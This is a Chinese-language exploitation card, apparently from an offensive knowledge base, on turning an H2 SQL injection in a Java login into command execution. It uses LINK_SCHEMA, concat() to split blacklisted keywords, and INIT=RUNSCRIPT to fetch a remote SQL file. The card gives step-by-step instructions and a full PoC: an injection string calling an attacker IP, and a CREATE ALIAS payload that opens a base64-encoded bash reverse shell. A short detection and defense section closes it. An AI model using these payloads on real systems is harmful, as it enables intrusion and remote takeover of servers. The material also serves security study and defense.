---
id: web-java-rce-h2-sqli-link-schema-init-runscript-concat-bypass
title: H2 SQL 注入经 LINK_SCHEMA 二次建连：concat 拆分绕过关键字黑名单，INIT=RUNSCRIPT 远程加载 SQL 创建 ALIAS 执行命令
type: scenario
domain: web
path: web/java/rce
technique: h2-sqli-link-schema-init-runscript-concat-waf-bypass
tags:
- java
- h2
- sqli
- jdbc
- link-schema
- init
- runscript
- create-alias
- waf-bypass
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1084
  verified_at: '2026-12-12T17:59:05+08:00'
  notes: 已对照原文与图片09/10/11核对：validateUser的String.format拼接与executeQuery单语句、SecurityUtils小写子串黑名单(runtime/process/exec/shell/file/script/groovy)、concat拆分INIT/RUNSCRIPT、LINK_SCHEMA二次建连、INIT=RUNSCRIPT远程1.sql与CREATE ALIAS均一致；dedup_review对三张候选卡的区分（堆叠CREATE ALIAS、用户可控JDBC URL过滤、LINK_SCHEMA driver类加载）经核对成立；原文未标注H2版本故未设affected_versions；原文声称接到shell但无截图，未复跑
url: /docs/web/java/rce/web-java-rce-h2-sqli-link-schema-init-runscript-concat-bypass/
draft: false
kb_aliases:
- H2 LINK_SCHEMA SQL 注入
- INIT RUNSCRIPT 远程 SQL
- H2 SQLi 关键字黑名单绕过
- concat 拼接绕过 WAF
- H2 CREATE ALIAS 命令执行
---

# 一句话结论

登录处把用户名/密码直接 `String.format` 拼进 H2 SQL 并用单条 `Statement.executeQuery` 执行（不能堆叠），且对整条 SQL 做 `runtime/process/exec/shell/file/script/groovy` 关键字黑名单；攻击者用 `union select ... from link_schema(...)` 在注入语句里建立第二个 H2 连接，JDBC URL 中的 `INIT=RUNSCRIPT FROM 'http://attacker/1.sql'` 由 H2 在连接时拉取并执行远程 SQL，远程 SQL 再 `CREATE ALIAS EXEC AS '...Runtime.getRuntime().exec(cmd)...'` 并 `CALL EXEC(...)`，即可绕过黑名单完成命令执行/反弹 shell；黑名单则用 `concat()` 把 `INIT`、`RUNSCRIPT` 等关键字拆成多段，使注入文本中不出现连续敏感词。

# 原理

- **注入形态**：`validateUser` 用 `String.format("SELECT * FROM users WHERE username = '%s' AND password = '%s'", ...)` 拼接，`SecurityUtils.check(query)` 只对整条 SQL 做小写后的子串黑名单（`runtime`、`process`、`exec`、`shell`、`file`、`script`、`groovy`），随后 `connection.createStatement().executeQuery(query)` 执行。单条 `executeQuery` 无法 `;` 堆叠第二条语句，因此不能直接 `CREATE ALIAS`。
- **LINK_SCHEMA 二次建连**：H2 内置表函数 `LINK_SCHEMA('schema','driver','url','user','password','sourceSchema')` 会用给定 JDBC URL 打开一个新的 H2 连接并创建链接 schema。把注入做成 `union select '1','2','3' from link_schema('TEST2','',<url>,'sa','sa','PUBLIC')`，原查询列数对齐即可让 H2 在求值该表函数时建立第二连接。
- **INIT=RUNSCRIPT 执行远程 SQL**：第二连接的 URL 为 `jdbc:h2:mem:testdb1;TRACE_LEVEL_SYSTEM_OUT=3;INIT=RUNSCRIPT FROM 'http://attacker/1.sql'`。H2 在建立连接时按 `INIT` 执行 SQL，`RUNSCRIPT FROM` 拉取远程脚本；因此真正危险的 `Runtime`、`exec` 等字面量放在远程 1.sql 中，不经过应用的注入黑名单。
- **远程 SQL 落地命令**：`1.sql` 内容为 `CREATE ALIAS EXEC AS 'String shellexec(String cmd) throws java.io.IOException {Runtime.getRuntime().exec(cmd);return "1";}';CALL EXEC('bash -c {echo,<base64>}|{base64,-d}|{bash,-i}')`，`CREATE ALIAS` 用 Java 源码定义函数，`CALL` 时执行任意命令（示例为 base64 编码的 bash 反弹 shell）。
- **黑名单绕过**：直接写 `...INIT=RUNSCRIPT FROM...` 会在整条 query 中出现 `script` 被拦；改用 `concat('jdbc:h2:mem:testdb1;TRACE_LEVEL_SYSTEM_OUT=3;IN','IT=RUNSC','RIPT FROM ''http://attacker/1.sql''')`，注入文本里分别只有 `IN`、`IT=RUNSC`、`RIPT`，运行时才拼成 `INIT=RUNSCRIPT`。这利用了“黑名单检查的是查询文本、而 SQL 在数据库端求值”的差异，任何数据库端字符串函数（`concat`、`||`、`char()`）都可达到同样效果。
- **为什么可行**：黑名单只覆盖少量关键字且不递归检查函数调用结果；`executeQuery` 虽不能堆叠，但 `LINK_SCHEMA` 是合法的表函数，可在单条 SELECT 内触发数据库外连并执行 INIT 脚本；H2 默认允许 `INIT` 与 `CREATE ALIAS`（1.4.x 默认行为）。

# 触发条件

- 后端数据库为 H2，且注入可进入单条 SELECT（`Statement.executeQuery`；无需堆叠）。
- H2 版本支持 `LINK_SCHEMA` 表函数与 JDBC URL `INIT`/`RUNSCRIPT`（常见 1.4.x 默认支持；原文未标注版本）。
- 应用服务器可出站访问攻击者 HTTP 服务（拉取 1.sql），或 1.sql 能通过其它可达路径提供。
- 存在关键字黑名单但仅做字符串子串匹配；注入点列数可对齐 union select。
- 数据库连接用户具备执行 `CREATE ALIAS`/`CALL` 的权限（H2 嵌入式默认 `sa` 即可）。

# 利用步骤

1. 确认注入与列数：登录处用户名/密码可注入，`SELECT * FROM users` 为 3 列时用 `union select '1','2','3' from ...` 对齐。
2. 在公网可控服务器放置 `1.sql`：`CREATE ALIAS EXEC AS '<Java 源码，Runtime.exec>';CALL EXEC('<命令>')`；命令建议 base64 编码避免引号问题。
3. 构造绕过黑名单的注入（`concat` 拆分 `INIT`/`RUNSCRIPT`）：
   `admin' union select '1','2','3' from link_schema('TEST2','',concat('jdbc:h2:mem:testdb1;TRACE_LEVEL_SYSTEM_OUT=3;IN','IT=RUNSC','RIPT FROM ''http://<attacker>/1.sql'''),'sa','sa','PUBLIC') -- `
4. 在登录框提交该用户名（密码任意），后端拼 SQL 并执行；`link_schema` 建立第二连接时 H2 拉取并执行 1.sql。
5. 远程 1.sql 中的 `CALL EXEC` 执行 bash 命令，反弹 shell 到监听端。

# PoC

注入语句（原文）：

```sql
admin' union select '1','2','3' from link_schema('TEST2', '', concat('jdbc:h2:mem:testdb1;TRACE_LEVEL_SYSTEM_OUT=3;IN','IT=RUNSC','RIPT FROM ''http://192.168.28.8:7897/1.sql'''), 'sa', 'sa', 'PUBLIC') --
```

远程 `1.sql`（原文）：

```sql
CREATE ALIAS EXEC AS 'String shellexec(String cmd) throws java.io.IOException {Runtime.getRuntime().exec(cmd);return "1";}';
CALL EXEC ('bash -c {echo,YmFzaCAtaSA+Ji9kZXYvdGNwL2lwLzg4ODggMD4mMQ==}|{base64,-d}|{bash,-i}')
```

被绕过的校验代码结构（原文）：

```java
String query = String.format("SELECT * FROM users WHERE username = '%s' AND password = '%s'", username, password);
if (!SecurityUtils.check(query)) return false;   // 子串黑名单 runtime/process/exec/shell/file/script/groovy
try (Statement stmt = this.connection.createStatement()) { stmt.executeQuery(query); }
```

说明：原文在登录框发包后成功接到反弹 shell；H2 具体版本未标注，本卡按原文手法整理，未复跑。

# 变体与关联

- 不依赖出网：把 `INIT=CREATE ALIAS ... EXEC ...\;CALL EXEC(...)` 直接写进 LINK_SCHEMA 的 URL（H2 1.4.200 支持，见 [[web-java-deserialization-h2-jdbc-init-create-alias-rce]]），但 URL 中 `Runtime`/`exec` 字面量仍需用 concat/char 等方式拆开以绕过黑名单。
- LINK_SCHEMA 的其它利用面：driver 参数可触发 `Class.forName` 类加载（见 [[web-java-component-skywalking-graphql-metricname-sqli-h2-file-write-link-schema-rce]]）；url 参数还可指向远程 H2 TCP 服务做二次利用。
- 黑名单绕过可泛化：任何“拼接后交给下游解释器”的场景（SQL、命令、模板），检查文本与执行文本不一致即可用 concat、`||`、`char()`、编码、注释拆分绕过；应使用参数化/白名单而非关键字黑名单。
- 边界：H2 2.x 对 `INIT`/`CREATE ALIAS` 有更严格限制；数据库用户无 `CREATE ALIAS` 权限、无法出网、WAF 对 union/link_schema 函数名拦截或做 AST 级检测时链失败。

# 检测与防御

- 检测：登录参数中出现 `union`、`link_schema`、`concat(`、`INIT=`、`RUNSCRIPT`、`CREATE ALIAS` 等片段；H2 进程外连攻击者 HTTP 拉取 `.sql`；数据库日志出现 `LINK_SCHEMA`/`CREATE ALIAS`/`CALL` 调用；Java 进程派生 `bash/sh` 子进程。
- 防御：使用 PreparedStatement 参数化查询；对输入做类型/白名单校验而非关键字黑名单；H2 升级并收紧 `INIT`/`CREATE ALIAS`（设置 `ALLOW_LITERALS=NONE`、禁用 `INIT` 等）；限制数据库进程与应用的出站访问；数据库账号最小权限（禁止 CREATE ALIAS）。
